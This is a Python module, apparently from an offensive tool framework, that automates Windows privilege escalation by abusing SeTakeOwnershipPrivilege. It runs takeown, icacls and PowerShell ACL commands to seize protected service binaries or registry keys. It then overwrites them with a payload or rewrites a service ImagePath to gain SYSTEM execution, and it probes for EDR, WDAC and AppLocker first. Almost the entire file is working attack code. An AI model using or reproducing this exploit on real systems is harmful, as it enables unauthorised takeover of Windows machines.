"""
winxploit.modules.escalation.token.setakeownership - SeTakeOwnershipPrivilege Abuse
=====================================================================================

Abuses **SeTakeOwnershipPrivilege** to take ownership of protected files
or registry keys, modify their DACLs to grant full control, and then
overwrite them with a payload.

The attack chain:

1. ``takeown /f <path>`` -- take ownership of the target file/key.
2. ``icacls <path> /grant <user>:F`` -- grant the current user full
   control.
3. Overwrite the file with a payload or modify the registry value.
4. Cleanup: restore original ownership and ACLs.

Common targets include service binaries in ``System32``, DLLs loaded by
SYSTEM services, and protected registry keys such as service ImagePath
values.

Prerequisites:
    SeTakeOwnershipPrivilege must be **Enabled** in the current token.

MITRE ATT&CK: T1222.001 (File and Directory Permissions Modification:
               Windows File and Directory Permissions Modification)

:copyright: (c) 2026 Hackchive Labs
:license: Proprietary
"""

from __future__ import annotations

import logging
import re
from datetime import UTC, datetime
from typing import Any

from winxploit.core.module_base import (
    BaseModule,
    OpsecRating,
    OptionType,
    Reliability,
    RequiredAccess,
)
from winxploit.core.module_result import (
    Artifact,
    ArtifactAction,
    ArtifactType,
    CheckResult,
    ModuleResult,
)
from winxploit.utils.defense_check import (
    check_applocker_status,
    check_edr_presence,
    check_wdac_status,
)
from winxploit.utils.locale import parse_whoami_priv, sanitize_command_arg

logger = logging.getLogger(__name__)

# ---------------------------------------------------------------------------
# Constants
# ---------------------------------------------------------------------------

_TARGET_TYPES = ["file", "registry"]


class SeTakeOwnershipAbuse(BaseModule):
    """Abuse SeTakeOwnershipPrivilege to take ownership of protected
    files or registry keys, modify ACLs, and plant a payload for
    SYSTEM-level code execution.
    """

    # -- Module metadata ----------------------------------------------------

    name = "escalation/token/setakeownership"
    description = (
        "Abuse SeTakeOwnershipPrivilege to take ownership of protected "
        "files/registry keys, modify ACLs, and plant payloads"
    )
    authors = ["Hackchive Labs"]
    references = [
        "https://attack.mitre.org/techniques/T1222/001/",
        "https://github.com/gtworek/Priv2Admin",
        "https://book.hacktricks.xyz/windows-hardening/windows-local-privilege-escalation/privilege-escalation-abusing-tokens/setakeownershipprivilege",
    ]
    mitre_attack = ["T1222.001"]
    target_os = ["Windows 10", "Windows 11", "Windows Server 2016",
                 "Windows Server 2019", "Windows Server 2022"]
    required_privileges = ["SeTakeOwnershipPrivilege"]
    required_access = RequiredAccess.LOCAL_SHELL
    opsec_rating = OpsecRating.HIGH
    opsec_artifacts = [
        "File/registry ownership change",
        "ACL modification on target object",
        "Process creation (takeown, icacls, reg)",
    ]
    reliability = Reliability.STABLE
    cleanup_supported = True

    # Cleanup state
    _original_owner: str | None
    _original_acl_backup: str | None
    _target_path: str | None
    _target_type: str | None

    def __init__(self) -> None:
        self._original_owner = None
        self._original_acl_backup = None
        self._target_path = None
        self._target_type = None
        super().__init__()

    # -- Options ------------------------------------------------------------

    def _register_options(self) -> None:
        self.register_option(
            name="SESSION",
            description="Session to use for execution",
            option_type=OptionType.INTEGER,
            required=True,
            default=1,
        )
        self.register_option(
            name="TARGET_PATH",
            description="Path to the file or registry key to take ownership of",
            option_type=OptionType.PATH,
            required=True,
        )
        self.register_option(
            name="TARGET_TYPE",
            description="Type of target: file or registry",
            option_type=OptionType.ENUM,
            required=True,
            default="file",
            choices=_TARGET_TYPES,
        )
        self.register_option(
            name="COMMAND",
            description="Command/payload to write (for registry targets) or path to replacement file",
            option_type=OptionType.STRING,
            required=True,
        )

    # ======================================================================
    # Lifecycle
    # ======================================================================

    async def check(self, session: Any) -> CheckResult:
        """Verify SeTakeOwnershipPrivilege is present and enabled."""
        try:
            stdout, _, rc = await self._exec(session, "whoami /priv")
            if rc != 0 or not stdout:
                return CheckResult.not_vulnerable(
                    details="Unable to enumerate token privileges",
                )

            privs = parse_whoami_priv(stdout)
            priv_match = next(
                (p for p in privs if p.name == "SeTakeOwnershipPrivilege"),
                None,
            )
            if priv_match is None:
                return CheckResult.not_vulnerable(
                    details="SeTakeOwnershipPrivilege is not present in the current token",
                )
            if not priv_match.enabled:
                return CheckResult(
                    vulnerable=True,
                    confidence=0.5,
                    details=(
                        "SeTakeOwnershipPrivilege is present but Disabled -- "
                        "may be possible to enable via AdjustTokenPrivileges"
                    ),
                )

            # Verify the target exists
            target_path = self.get_option("TARGET_PATH")
            target_type = self.get_option("TARGET_TYPE")

            if target_type == "file":
                stdout, _, rc = await self._exec(
                    session,
                    f'if exist "{target_path}" (echo EXISTS) else (echo MISSING)',
                )
                if "MISSING" in stdout:
                    return CheckResult(
                        vulnerable=True,
                        confidence=0.7,
                        details=(
                            f"SeTakeOwnershipPrivilege is Enabled but target "
                            f"file '{target_path}' does not exist"
                        ),
                    )
            elif target_type == "registry":
                stdout, _, rc = await self._exec(
                    session, f'reg query "{target_path}" 2>nul'
                )
                if rc != 0:
                    return CheckResult(
                        vulnerable=True,
                        confidence=0.7,
                        details=(
                            f"SeTakeOwnershipPrivilege is Enabled but target "
                            f"registry key '{target_path}' is not accessible"
                        ),
                    )

            return CheckResult.likely_vulnerable(
                confidence=0.95,
                details=(
                    f"SeTakeOwnershipPrivilege is Enabled and target "
                    f"'{target_path}' is accessible"
                ),
            )

        except Exception as exc:
            return CheckResult.not_vulnerable(details=f"Check failed: {exc}")

    async def run(self, session: Any) -> ModuleResult:
        """Take ownership of target, modify ACLs, and plant payload."""
        start_time = datetime.now(UTC)
        output_lines: list[str] = []
        artifacts: list[Artifact] = []

        output_lines.append("=" * 70)
        output_lines.append("  SeTakeOwnershipPrivilege Abuse -- ACL Modification")
        output_lines.append("=" * 70)
        output_lines.append("")

        target_path = self.get_option("TARGET_PATH")
        target_type = self.get_option("TARGET_TYPE")
        command = self.get_option("COMMAND")

        self._target_path = target_path
        self._target_type = target_type

        try:
            # Step 1: Verify privilege
            output_lines.append("[*] Verifying SeTakeOwnershipPrivilege ...")
            stdout, _, rc = await self._exec(session, "whoami /priv")
            if rc != 0:
                return ModuleResult.failure(
                    error="Failed to enumerate privileges",
                    output="\n".join(output_lines),
                )

            privs = parse_whoami_priv(stdout)
            priv_match = next(
                (p for p in privs if p.name == "SeTakeOwnershipPrivilege"),
                None,
            )
            if priv_match is None or not priv_match.enabled:
                return ModuleResult.failure(
                    error=(
                        f"SeTakeOwnershipPrivilege is not enabled "
                        f"(present={priv_match is not None})"
                    ),
                    output="\n".join(output_lines),
                )
            output_lines.append("[+] SeTakeOwnershipPrivilege is Enabled")
            output_lines.append("")

            # Get current username
            stdout, _, _ = await self._exec(session, "whoami")
            current_user = stdout.strip()
            output_lines.append(f"[*] Current user: {current_user}")
            output_lines.append("")

            if target_type == "file":
                result_data, file_artifacts = await self._abuse_file(
                    session, target_path, command, current_user, output_lines
                )
                artifacts.extend(file_artifacts)
            elif target_type == "registry":
                result_data, reg_artifacts = await self._abuse_registry(
                    session, target_path, command, current_user, output_lines
                )
                artifacts.extend(reg_artifacts)
            else:
                return ModuleResult.failure(
                    error=f"Unknown target type: {target_type}",
                    output="\n".join(output_lines),
                )

            if not result_data.get("success"):
                return ModuleResult.failure(
                    error=result_data.get("error", "Unknown error"),
                    output="\n".join(output_lines),
                )

        except Exception as exc:
            return ModuleResult.failure(
                error=f"SeTakeOwnershipAbuse execution failed: {exc}",
                output="\n".join(output_lines),
            )

        output_lines.append("")
        output_lines.append("=" * 70)
        output_lines.append("  OWNERSHIP ABUSE COMPLETE")
        output_lines.append("=" * 70)

        end_time = datetime.now(UTC)
        return ModuleResult.ok(
            output="\n".join(output_lines),
            structured_data={
                "privilege": "SeTakeOwnershipPrivilege",
                "target_path": target_path,
                "target_type": target_type,
                "current_user": current_user,
                "result": result_data,
            },
            artifacts_created=artifacts,
            mitre_techniques_used=["T1222.001"],
            start_time=start_time,
            end_time=end_time,
        )

    async def cleanup(self, session: Any) -> bool:
        """Restore original ownership and ACLs."""
        success = True

        if not self._target_path:
            return True

        if self._target_type == "file":
            # Restore ownership
            if self._original_owner:
                _, _, rc = await self._exec(
                    session,
                    f'icacls "{self._target_path}" /setowner "{self._original_owner}"',
                )
                if rc != 0:
                    success = False

            # Restore ACLs from backup
            if self._original_acl_backup:
                _, _, rc = await self._exec(
                    session,
                    f'icacls "{self._target_path}" /restore "{self._original_acl_backup}"',
                )
                if rc != 0:
                    success = False
                else:
                    await self._exec(
                        session,
                        f'del /f /q "{self._original_acl_backup}"',
                    )

        elif self._target_type == "registry":
            # Registry cleanup is more complex; attempt to restore owner
            if self._original_owner:
                _, _, rc = await self._exec(
                    session,
                    f'powershell.exe -NoProfile -Command "'
                    f"$acl = Get-Acl -Path 'Registry::{self._target_path}'; "
                    f"$owner = New-Object System.Security.Principal.NTAccount('{self._original_owner}'); "
                    f"$acl.SetOwner($owner); "
                    f"Set-Acl -Path 'Registry::{self._target_path}' -AclObject $acl"
                    f'"',
                )
                if rc != 0:
                    success = False

        return success

    async def pre_flight_checks(self, session: Any) -> list[str]:
        """Check for EDR, WDAC, and AppLocker before exploitation.

        Ownership changes, ACL modifications, and file/registry overwrites
        are heavily monitored operations that EDR products will detect.
        """
        warnings: list[str] = []

        # Check for EDR/AV products
        try:
            edr_products = await check_edr_presence(session)
            if edr_products:
                warnings.append(
                    f"EDR/AV detected: {', '.join(edr_products)}. "
                    "Ownership changes and ACL modifications are heavily "
                    "monitored and likely to trigger alerts."
                )
        except Exception:
            pass

        # Check WDAC (blocks unsigned binaries from executing)
        try:
            wdac_active = await check_wdac_status(session)
            if wdac_active:
                warnings.append(
                    "WDAC (Windows Defender Application Control) is ENFORCING. "
                    "Replaced binaries may be blocked from executing "
                    "if they are not signed or do not match CI policy."
                )
        except Exception:
            pass

        # Check AppLocker
        try:
            applocker_enabled, applocker_rules = await check_applocker_status(
                session
            )
            if applocker_enabled:
                rule_summary = ", ".join(
                    f"{k}={v}" for k, v in applocker_rules.items()
                )
                warnings.append(
                    f"AppLocker is ENFORCING (rules: {rule_summary}). "
                    "Payload execution may be blocked by DLL or Exe rules."
                )
        except Exception:
            pass

        return warnings

    # ======================================================================
    # Abuse implementations
    # ======================================================================

    async def _abuse_file(
        self,
        session: Any,
        target_path: str,
        payload_source: str,
        current_user: str,
        output_lines: list[str],
    ) -> tuple[dict[str, Any], list[Artifact]]:
        """Take ownership of a file, modify ACLs, and overwrite it."""
        artifacts: list[Artifact] = []

        # Save current owner for cleanup
        output_lines.append(f"[*] Querying current owner of {target_path} ...")
        stdout, _, rc = await self._exec(
            session, f'icacls "{target_path}"'
        )
        if rc == 0 and stdout:
            # Try to extract owner from icacls output
            owner_match = re.search(r"Owner:\s*(.+)", stdout)
            if owner_match:
                self._original_owner = owner_match.group(1).strip()
                output_lines.append(
                    f"[*] Current owner: {self._original_owner}"
                )

        # Save ACL backup
        backup_dir = target_path.rsplit("\\", 1)[0] if "\\" in target_path else "C:\\Windows\\Temp"
        acl_backup = f"{backup_dir}\\acl_backup.txt"
        output_lines.append(f"[*] Saving ACL backup to {acl_backup} ...")
        stdout, _, rc = await self._exec(
            session,
            f'icacls "{target_path}" /save "{acl_backup}" /t /q',
        )
        if rc == 0:
            self._original_acl_backup = acl_backup
            output_lines.append("[+] ACL backup saved")
        else:
            output_lines.append("[!] ACL backup failed (continuing anyway)")

        # Step 1: Take ownership
        output_lines.append(f"[*] Taking ownership of {target_path} ...")
        stdout, stderr, rc = await self._exec(
            session, f'takeown /f "{target_path}"'
        )
        if rc != 0:
            return {
                "success": False,
                "error": f"takeown failed: {stderr.strip() or stdout.strip()}",
            }, artifacts

        output_lines.append("[+] Ownership taken successfully")
        artifacts.append(
            Artifact(
                artifact_type=ArtifactType.FILE,
                path=target_path,
                action=ArtifactAction.MODIFIED,
                description=f"Ownership changed to {current_user}",
            )
        )

        # Step 2: Grant full control
        output_lines.append(f"[*] Granting {current_user} full control ...")
        stdout, stderr, rc = await self._exec(
            session,
            f'icacls "{target_path}" /grant {current_user}:F',
        )
        if rc != 0:
            return {
                "success": False,
                "error": f"icacls /grant failed: {stderr.strip() or stdout.strip()}",
            }, artifacts

        output_lines.append("[+] Full control granted")

        # Step 3: Overwrite the file with payload
        output_lines.append(
            f"[*] Overwriting {target_path} with {payload_source} ..."
        )
        stdout, stderr, rc = await self._exec(
            session, f'copy /y "{payload_source}" "{target_path}"'
        )
        if rc != 0:
            return {
                "success": False,
                "error": f"File overwrite failed: {stderr.strip() or stdout.strip()}",
            }, artifacts

        output_lines.append("[+] File overwritten successfully")
        output_lines.append("[*] Restart the associated service to trigger execution")

        return {"success": True, "overwritten": target_path}, artifacts

    async def _abuse_registry(
        self,
        session: Any,
        target_key: str,
        command: str,
        current_user: str,
        output_lines: list[str],
    ) -> tuple[dict[str, Any], list[Artifact]]:
        """Take ownership of a registry key and modify its value."""
        artifacts: list[Artifact] = []

        # Sanitize COMMAND to prevent injection into reg add
        try:
            safe_command = sanitize_command_arg(command)
        except ValueError as exc:
            return {
                "success": False,
                "error": f"COMMAND contains unsafe characters: {exc}",
            }, artifacts

        # Step 1: Take ownership via PowerShell
        output_lines.append(f"[*] Taking ownership of registry key: {target_key}")

        # Determine PowerShell registry path prefix
        if target_key.upper().startswith("HKLM\\"):
            ps_reg_path = "HKLM:\\" + target_key[5:]
        elif target_key.upper().startswith("HKCU\\"):
            ps_reg_path = "HKCU:\\" + target_key[5:]
        else:
            ps_reg_path = target_key

        # Extract the subkey path (strip HKLM\ prefix if present)
        hklm_prefix = "HKLM\\"
        subkey_path = target_key[len(hklm_prefix):] if target_key.upper().startswith(hklm_prefix) else target_key

        ps_cmd = (
            f"$key = [Microsoft.Win32.Registry]::LocalMachine.OpenSubKey("
            f"'{subkey_path}',"
            f"[Microsoft.Win32.RegistryKeyPermissionCheck]::ReadWriteSubTree,"
            f"[System.Security.AccessControl.RegistryRights]::TakeOwnership);"
            f"$acl = $key.GetAccessControl();"
            f"$owner = [System.Security.Principal.NTAccount]'{current_user}';"
            f"$acl.SetOwner($owner);"
            f"$key.SetAccessControl($acl);"
            f"Write-Output 'Ownership taken'"
        )

        stdout, stderr, rc = await self._exec(
            session,
            f'powershell.exe -NoProfile -ExecutionPolicy Bypass -Command "{ps_cmd}"',
        )

        if rc != 0:
            # Fallback: try using the SubInACL approach or reg.exe
            output_lines.append(
                "[!] PowerShell ownership failed, attempting alternative ..."
            )
            # Use regini or manual approach
            stdout, stderr, rc = await self._exec(
                session,
                f'powershell.exe -NoProfile -Command "'
                f"$acl = Get-Acl -Path 'Registry::{target_key}'; "
                f"$rule = New-Object System.Security.AccessControl.RegistryAccessRule("
                f"'{current_user}','FullControl','Allow'); "
                f"$acl.SetAccessRule($rule); "
                f"Set-Acl -Path 'Registry::{target_key}' -AclObject $acl"
                f'"',
            )
            if rc != 0:
                return {
                    "success": False,
                    "error": f"Registry ownership change failed: {stderr.strip() or stdout.strip()}",
                }, artifacts

        output_lines.append("[+] Registry key ownership taken")
        artifacts.append(
            Artifact(
                artifact_type=ArtifactType.REGISTRY,
                path=target_key,
                action=ArtifactAction.MODIFIED,
                description=f"Registry key ownership changed to {current_user}",
            )
        )

        # Step 2: Modify the registry value
        output_lines.append(f"[*] Setting ImagePath to: {command}")
        stdout, stderr, rc = await self._exec(
            session,
            f'reg add "{target_key}" /v ImagePath /t REG_EXPAND_SZ '
            f'/d "{safe_command}" /f',
        )

        if rc != 0:
            return {
                "success": False,
                "error": f"Registry modification failed: {stderr.strip() or stdout.strip()}",
            }, artifacts

        output_lines.append("[+] Registry value modified successfully")
        output_lines.append("[*] Restart the associated service to trigger execution")

        return {"success": True, "registry_key": target_key, "new_value": command}, artifacts

    # ======================================================================
    # Helpers
    # ======================================================================

    async def _exec(self, session: Any, command: str) -> tuple[str, str, int]:
        """Execute a command and return (stdout, stderr, return_code)."""
        result = await session.execute(command)
        if hasattr(result, "stdout"):
            return (
                result.stdout or "",
                getattr(result, "stderr", "") or "",
                getattr(result, "return_code", 0),
            )
        return (str(result) if result else "", "", 0)

